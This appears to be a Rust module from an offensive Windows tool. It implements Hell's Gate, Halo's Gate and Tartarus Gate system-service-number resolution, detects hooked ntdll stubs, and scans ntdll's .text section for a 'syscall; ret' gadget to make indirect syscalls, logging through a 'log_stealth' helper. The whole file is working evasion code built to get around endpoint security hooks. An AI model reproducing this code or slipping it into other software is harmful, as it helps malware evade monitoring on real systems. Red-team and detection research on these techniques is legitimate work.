#![allow(dead_code)]

use std::ffi::CString;

use windows::core::PCSTR;
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};

use crate::logger::{log_debug, log_stealth, log_warn};

const STUB_PREFIX: [u8; 4] = [0x4C, 0x8B, 0xD1, 0xB8];
const STUB_TAIL: [u8; 3] = [0x0F, 0x05, 0xC3];
const JMP_HOOK: u8 = 0xE9;
const JMP_RIP_HOOK: [u8; 2] = [0xFF, 0x25];
const STUB_STRIDE: usize = 32;
const MAX_SCAN_DELTA: usize = 512;
const MAX_PLAUSIBLE_SSN: u32 = 0x2000;

fn ntdll_base() -> Option<*const u8> {
    unsafe {
        let name = CString::new("ntdll.dll").ok()?;
        let h = GetModuleHandleA(PCSTR(name.as_ptr() as *const u8)).ok()?;
        Some(h.0 as *const u8)
    }
}

unsafe fn read_ssn_at(addr: *const u8) -> Option<u32> {
    let first4 = std::slice::from_raw_parts(addr, 4);
    if first4 != STUB_PREFIX {
        return None;
    }
    let bytes = std::slice::from_raw_parts(addr.add(4), 4);
    let ssn = u32::from_le_bytes([bytes[0], bytes[1], bytes[2], bytes[3]]);
    if ssn > MAX_PLAUSIBLE_SSN {
        return None;
    }
    Some(ssn)
}

unsafe fn is_hooked(addr: *const u8) -> bool {
    let first = *addr;
    if first == JMP_HOOK {
        return true;
    }
    let first2 = [first, *addr.add(1)];
    first2 == JMP_RIP_HOOK
}

pub fn resolve_ssn(func_name: &str) -> Option<u32> {
    unsafe {
        let ntdll_cstr = CString::new("ntdll.dll").ok()?;
        let h_ntdll = GetModuleHandleA(PCSTR(ntdll_cstr.as_ptr() as *const u8)).ok()?;

        let name_cstr = CString::new(func_name).ok()?;
        let func_addr = GetProcAddress(h_ntdll, PCSTR(name_cstr.as_ptr() as *const u8))?;
        let addr = func_addr as *const u8;

        if let Some(ssn) = read_ssn_at(addr) {
            log_stealth(&format!("SSN({}) = {:#X} (Hell's Gate)", func_name, ssn));
            return Some(ssn);
        }

        if !is_hooked(addr) {
            log_warn(&format!("{} has an unknown prologue", func_name));
        }

        if let Some(ssn) = halo_gate(addr) {
            log_stealth(&format!("SSN({}) = {:#X} (Halo's Gate)", func_name, ssn));
            return Some(ssn);
        }

        if let Some(ssn) = tartarus_gate(addr) {
            log_stealth(&format!("SSN({}) = {:#X} (Tartarus Gate)", func_name, ssn));
            return Some(ssn);
        }

        log_debug(&format!("SSN({}) could not be resolved", func_name));
        None
    }
}

unsafe fn halo_gate(hooked_addr: *const u8) -> Option<u32> {
    let func_start = hooked_addr as usize;

    for delta in 1..=MAX_SCAN_DELTA {
        let down = func_start.wrapping_sub(delta * STUB_STRIDE);
        if let Some(ssn) = read_ssn_at(down as *const u8) {
            return Some(ssn.wrapping_add(delta as u32));
        }

        let up = func_start.wrapping_add(delta * STUB_STRIDE);
        if let Some(ssn) = read_ssn_at(up as *const u8) {
            return Some(ssn.wrapping_sub(delta as u32));
        }
    }

    None
}

unsafe fn tartarus_gate(hooked_addr: *const u8) -> Option<u32> {
    let func_start = hooked_addr as usize;

    for delta in 1..=MAX_SCAN_DELTA {
        let down = func_start.wrapping_sub(delta);
        if let Some(ssn) = read_ssn_at(down as *const u8) {
            return Some(ssn.wrapping_add((delta as f32 / STUB_STRIDE as f32).round() as u32));
        }

        let up = func_start.wrapping_add(delta);
        if let Some(ssn) = read_ssn_at(up as *const u8) {
            return Some(ssn.wrapping_sub((delta as f32 / STUB_STRIDE as f32).round() as u32));
        }
    }

    None
}

fn find_text_section(base: *const u8) -> Option<(usize, usize)> {
    unsafe {
        let dos = base as *const winapi::um::winnt::IMAGE_DOS_HEADER;
        if (*dos).e_magic != 0x5A4D {
            return None;
        }
        let nt_off = (*dos).e_lfanew as usize;
        let nt = base.add(nt_off) as *const winapi::um::winnt::IMAGE_NT_HEADERS64;
        if (*nt).Signature != 0x0000_4550 {
            return None;
        }

        let file_hdr = &(*nt).FileHeader;
        let sec_off = nt_off
            + 4
            + std::mem::size_of::<winapi::um::winnt::IMAGE_FILE_HEADER>()
            + file_hdr.SizeOfOptionalHeader as usize;

        let num_sections = file_hdr.NumberOfSections as usize;
        for i in 0..num_sections {
            let sec = base.add(
                sec_off + i * std::mem::size_of::<winapi::um::winnt::IMAGE_SECTION_HEADER>(),
            ) as *const winapi::um::winnt::IMAGE_SECTION_HEADER;
            let name = &(*sec).Name;
            if name[0] == b'.'
                && name[1] == b't'
                && name[2] == b'e'
                && name[3] == b'x'
                && name[4] == b't'
            {
                let va = (*sec).VirtualAddress as usize;
                let vsize = *(*sec).Misc.VirtualSize() as usize;
                return Some((va, vsize));
            }
        }
        None
    }
}

pub fn find_syscall_gadget() -> Option<usize> {
    unsafe {
        let base = ntdll_base()?;
        let (text_va, text_size) = find_text_section(base)?;
        let scan = base.add(text_va);
        let scan_len = text_size;

        let mut i = 0usize;
        while i + STUB_TAIL.len() <= scan_len {
            let bytes = std::slice::from_raw_parts(scan.add(i), STUB_TAIL.len());
            if bytes == STUB_TAIL {
                let gadget = scan.add(i) as usize;
                log_stealth(&format!("Indirect syscall gadget found at {:#X}", gadget));
                return Some(gadget);
            }
            i += 1;
        }

        log_warn("No `syscall; ret` sequence found; scanning stub tails");

        let name = CString::new("NtClose").ok()?;
        let h = GetModuleHandleA(PCSTR(b"ntdll.dll\0".as_ptr())).ok()?;
        if let Some(addr) = GetProcAddress(h, PCSTR(name.as_ptr() as *const u8)) {
            let stub = addr as *const u8;
            if read_ssn_at(stub).is_some() {
                let tail = std::slice::from_raw_parts(stub.add(0x12), 3);
                if tail == STUB_TAIL {
                    log_stealth(&format!(
                        "Fallback gadget inside NtClose at {:#X}",
                        stub.add(0x12) as usize
                    ));
                    return Some(stub.add(0x12) as usize);
                }
            }
        }

        None
    }
}